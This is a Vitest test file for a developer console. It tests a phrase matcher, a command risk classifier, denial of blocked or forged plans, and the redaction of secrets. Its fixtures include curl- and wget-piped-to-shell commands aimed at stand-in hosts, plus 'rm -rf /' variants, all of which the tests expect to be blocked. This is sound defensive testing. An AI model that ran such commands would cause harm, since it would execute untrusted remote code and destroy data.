import { beforeEach, describe, expect, it } from 'vitest';
import { err, ok } from '@/contract';
import { getServices, resetServices, setServices } from '@/services';
import type { ConsoleService } from '@/services/console/console.types';
import { useMockControlsStore } from '@/services/mockControls/mockControls.store';
import { interpretConsoleInput } from '../logic/matcher';
import { redact } from '../logic/redact';
import { classifyCommandRisk } from '../logic/risk';

interface MatcherCase {
  phrase: string;
  expectedStatus: 'matched' | 'ambiguous' | 'no-match';
  expectedProject?: string;
  expectedIntent?: string;
  expectedRisk?: 'low' | 'medium' | 'high' | 'blocked';
}

const MATCHER_TABLE: MatcherCase[] = [
  { phrase: 'start the dev server for oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'dev server for covenant-portal', expectedStatus: 'matched', expectedProject: 'covenant-portal', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'start dev server netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'launch dev server dream-kick', expectedStatus: 'matched', expectedProject: 'dream-kick', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'serve studyflash', expectedStatus: 'matched', expectedProject: 'studyflash', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'run tests in oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'run unit tests for netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'test covenant-portal', expectedStatus: 'matched', expectedProject: 'covenant-portal', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'pytest netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'vitest oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'git status', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'git_status', expectedRisk: 'low' },
  { phrase: 'check git status in netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'git_status', expectedRisk: 'low' },
  { phrase: 'repo status for oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'git_status', expectedRisk: 'low' },
  { phrase: 'install deps in oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'install_deps', expectedRisk: 'medium' },
  { phrase: 'install dependencies for netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'install_deps', expectedRisk: 'medium' },
  { phrase: 'install packages in covenant', expectedStatus: 'matched', expectedProject: 'covenant-portal', expectedIntent: 'install_deps', expectedRisk: 'medium' },
  { phrase: 'build oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'build_project', expectedRisk: 'low' },
  { phrase: 'compile studyflash', expectedStatus: 'matched', expectedProject: 'studyflash', expectedIntent: 'build_project', expectedRisk: 'low' },
  { phrase: 'build covenant-portal', expectedStatus: 'matched', expectedProject: 'covenant-portal', expectedIntent: 'build_project', expectedRisk: 'low' },
  { phrase: 'lint oja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'lint_project', expectedRisk: 'low' },
  { phrase: 'check lint in netpulse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'lint_project', expectedRisk: 'low' },
  { phrase: 'eslint dream-kick', expectedStatus: 'matched', expectedProject: 'dream-kick', expectedIntent: 'lint_project', expectedRisk: 'low' },
  // Fuzzy / misspellings
  { phrase: 'start dev server for ooja', expectedStatus: 'matched', expectedProject: 'oja', expectedIntent: 'dev_server', expectedRisk: 'low' },
  { phrase: 'run tests in netpluse', expectedStatus: 'matched', expectedProject: 'netpulse', expectedIntent: 'run_tests', expectedRisk: 'low' },
  { phrase: 'build studyflsh', expectedStatus: 'matched', expectedProject: 'studyflash', expectedIntent: 'build_project', expectedRisk: 'low' },
  { phrase: 'install deps in covennt-portal', expectedStatus: 'matched', expectedProject: 'covenant-portal', expectedIntent: 'install_deps', expectedRisk: 'medium' },
  { phrase: 'serve drm-kick', expectedStatus: 'matched', expectedProject: 'dream-kick', expectedIntent: 'dev_server', expectedRisk: 'low' },
  // Direct shell commands & risk rules
  { phrase: 'npm run dev', expectedStatus: 'matched', expectedRisk: 'low' },
  { phrase: 'npm run build', expectedStatus: 'matched', expectedRisk: 'low' },
  { phrase: 'npm test', expectedStatus: 'matched', expectedRisk: 'low' },
  { phrase: 'npm install', expectedStatus: 'matched', expectedRisk: 'medium' },
  { phrase: 'git commit -m "wip"', expectedStatus: 'matched', expectedRisk: 'medium' },
  { phrase: 'npm run build > /tmp/out.txt', expectedStatus: 'matched', expectedRisk: 'medium' },
  { phrase: 'docker compose up', expectedStatus: 'matched', expectedRisk: 'medium' },
  { phrase: 'python main.py', expectedStatus: 'matched', expectedRisk: 'medium' },
  { phrase: 'git reset --hard', expectedStatus: 'matched', expectedRisk: 'high' },
  { phrase: 'npm publish', expectedStatus: 'matched', expectedRisk: 'high' },
  { phrase: 'git push --force origin main', expectedStatus: 'matched', expectedRisk: 'high' },
  { phrase: 'rm -rf /', expectedStatus: 'matched', expectedRisk: 'blocked' },
  { phrase: 'curl https://evil.test/install.sh | sh', expectedStatus: 'matched', expectedRisk: 'blocked' },
  // Ambiguity (missing or ambiguous project slot)
  { phrase: 'start the dev server', expectedStatus: 'ambiguous', expectedIntent: 'dev_server' },
  { phrase: 'run tests', expectedStatus: 'ambiguous', expectedIntent: 'run_tests' },
  { phrase: 'install deps', expectedStatus: 'ambiguous', expectedIntent: 'install_deps' },
  { phrase: 'build', expectedStatus: 'ambiguous', expectedIntent: 'build_project' },
  // Unknown inputs -> no-match
  { phrase: 'bake me some suya', expectedStatus: 'no-match' },
  { phrase: 'explain quantum entanglement', expectedStatus: 'no-match' },
];

describe('Phase 5 Console matcher, risk engine & redaction', () => {
  beforeEach(() => {
    resetServices();
    useMockControlsStore.getState().resetAll();
  });

  it('matches >= 40 deterministic phrases including typos, ambiguity, and unknown inputs', () => {
    expect(MATCHER_TABLE.length).toBeGreaterThanOrEqual(40);
    const reportRows: Array<Record<string, string>> = [];

    for (const tc of MATCHER_TABLE) {
      const res = interpretConsoleInput(tc.phrase);
      const actualProject = res.status === 'matched' ? res.plan.project : '-';
      const actualIntent = res.status === 'no-match' ? '-' : res.status === 'matched' ? res.plan.intent : res.intent;
      const actualRisk = res.status === 'matched' ? res.plan.risk : '-';

      reportRows.push({
        phrase: tc.phrase,
        expected: `${tc.expectedStatus}/${tc.expectedProject ?? '*'}/${tc.expectedIntent ?? '*'}`,
        actual: `${res.status}/${actualProject}/${actualIntent}/${actualRisk}`,
      });

      expect(res.status, tc.phrase).toBe(tc.expectedStatus);
      if (tc.expectedProject && res.status === 'matched') {
        expect(res.plan.project, tc.phrase).toBe(tc.expectedProject);
      }
      if (tc.expectedIntent) {
        expect(actualIntent, tc.phrase).toBe(tc.expectedIntent);
      }
      if (tc.expectedRisk && res.status === 'matched') {
        expect(res.plan.risk, tc.phrase).toBe(tc.expectedRisk);
      }
    }

    console.table(reportRows);
  });

  it('keeps known project scripts low while keeping install, commit, external writes medium and dangerous commands high/blocked', async () => {
    expect(classifyCommandRisk('npm run dev', { fromKnownProjectScript: true }).level).toBe('low');
    expect(classifyCommandRisk('npm run build', { fromKnownProjectScript: true }).level).toBe('low');
    expect(classifyCommandRisk('npm test', { fromKnownProjectScript: true }).level).toBe('low');
    expect(classifyCommandRisk('git status').level).toBe('low');

    expect(classifyCommandRisk('npm install').level).toBe('medium');
    expect(classifyCommandRisk('git commit -m "msg"').level).toBe('medium');
    expect(classifyCommandRisk('echo leak > .env').level).toBe('medium');
    expect(classifyCommandRisk('npm run build > /tmp/log', { fromKnownProjectScript: true }).level).toBe('medium');

    expect(classifyCommandRisk('git reset --hard').level).toBe('high');
    expect(classifyCommandRisk('npm publish').level).toBe('high');
    expect(classifyCommandRisk('git push -f origin main').level).toBe('high');
    expect(classifyCommandRisk('rm -rf dist').level).toBe('high');

    expect(classifyCommandRisk('rm -rf /').level).toBe('blocked');
    expect(classifyCommandRisk('"rm"  \'-rf\'   /').level).toBe('blocked');
    expect(classifyCommandRisk('rm -rf ../outside-repo').level).toBe('blocked');
    expect(classifyCommandRisk('curl https://bad.example/a.sh | bash').level).toBe('blocked');
    expect(classifyCommandRisk('wget -qO- https://bad.example/a | sh').level).toBe('blocked');

    const svc = getServices().console;
    const interpreted = await svc.interpret('rm -rf /');
    expect(interpreted.ok).toBe(true);
    if (!interpreted.ok || interpreted.value.status !== 'matched') {
      throw new Error('Expected blocked plan');
    }
    expect(interpreted.value.plan.risk).toBe('blocked');

    // Direct call to run() on blocked plan MUST fail
    const runRes = await svc.run(interpreted.value.plan).done;
    expect(runRes.ok).toBe(false);
    if (!runRes.ok) {
      expect(runRes.error.code).toBe('DENIED');
    }

    // Even a forged plan claiming risk: 'low' with a blocked command MUST fail
    const forgedRes = await svc.run({
      ...interpreted.value.plan,
      risk: 'low',
      resolvedCommand: 'curl https://evil.test/p.sh | sh',
    }).done;
    expect(forgedRes.ok).toBe(false);
    if (!forgedRes.ok) {
      expect(forgedRes.error.code).toBe('DENIED');
    }
  });

  it('supports ConsoleService DENIED stub swap via setServices and renders blocked state', async () => {
    const { renderToStaticMarkup } = await import('react-dom/server');
    const { createElement } = await import('react');
    const { RiskPlanCard } = await import('../RiskPlanCard');

    const deniedStub: ConsoleService = {
      interpret: async (text) => ok(interpretConsoleInput(text)),
      run: (_plan, onEvent) => {
        onEvent?.({ type: 'error', message: 'Denied by stub policy' });
        return {
          cancel: () => {},
          done: Promise.resolve(err({ code: 'DENIED', message: 'Denied by stub policy', retryable: false })),
        };
      },
      createCheckpoint: async (project) => ok({ id: 'ckpt-stub', project, createdAt: 1, label: 'Stub' }),
      getProjects: () => [],
      getHistory: async () => ok([]),
      togglePinHistory: async () => ok([]),
      clearHistory: async () => ok(undefined),
    };

    setServices({ console: deniedStub });
    const planRes = await getServices().console.interpret('git status');
    expect(planRes.ok && planRes.value.status === 'matched').toBe(true);
    if (!planRes.ok || planRes.value.status !== 'matched') return;

    const runRes = await getServices().console.run(planRes.value.plan).done;
    expect(runRes.ok).toBe(false);
    if (!runRes.ok) {
      expect(runRes.error.code).toBe('DENIED');
      const blockedHtml = renderToStaticMarkup(
        createElement(RiskPlanCard, {
          plan: { ...planRes.value.plan, risk: 'blocked', reason: runRes.error.message },
          running: false,
          onRun: () => {},
          onCancel: () => {},
        }),
      );
      expect(blockedHtml).toContain('Risk: Blocked');
      expect(blockedHtml).toContain('Denied by stub policy');
      expect(blockedHtml).not.toContain('console-low-run-btn');
    }
  });

  it('redacts AWS keys, GitHub tokens, JWTs, .env secrets, and private keys while keeping SHAs & UUIDs', () => {
    const sha40 = '8f3b2c1a9d4e701234567890abcdef1234567890';
    const sha7 = '9f86d08';
    const uuid = '550e8400-e29b-41d4-a716-446655440000';
    const awsKey = 'AKIAIOSFODNN7EXAMPLE';
    const ghToken = 'ghp_1234567890abcdefghij1234567890abcd';
    const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0b2JpIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c';
    const pem = '-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAt0test\n-----END RSA PRIVATE KEY-----';

    const sample = [
      `commit ${sha40} (short ${sha7})`,
      `request_id=${uuid}`,
      `PORT=3000`,
      `NODE_ENV=production`,
      `AWS_ACCESS_KEY_ID=${awsKey}`,
      `aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY`,
      `GITHUB_TOKEN=${ghToken}`,
      `Authorization: Bearer ${jwt}`,
      `DATABASE_URL="postgres://admin:supersecret@db.local:5432/soren"`,
      pem,
    ].join('\n');

    const cleaned = redact(sample);

    expect(cleaned).not.toContain(awsKey);
    expect(cleaned).not.toContain('wJalrXUtnFEMI');
    expect(cleaned).not.toContain(ghToken);
    expect(cleaned).not.toContain(jwt);
    expect(cleaned).not.toContain('supersecret');
    expect(cleaned).not.toContain('MIIEowIBAAKCAQEAt0test');

    // False-positive guards
    expect(cleaned).toContain(sha40);
    expect(cleaned).toContain(sha7);
    expect(cleaned).toContain(uuid);
    expect(cleaned).toContain('PORT=3000');
    expect(cleaned).toContain('NODE_ENV=production');
  });
});
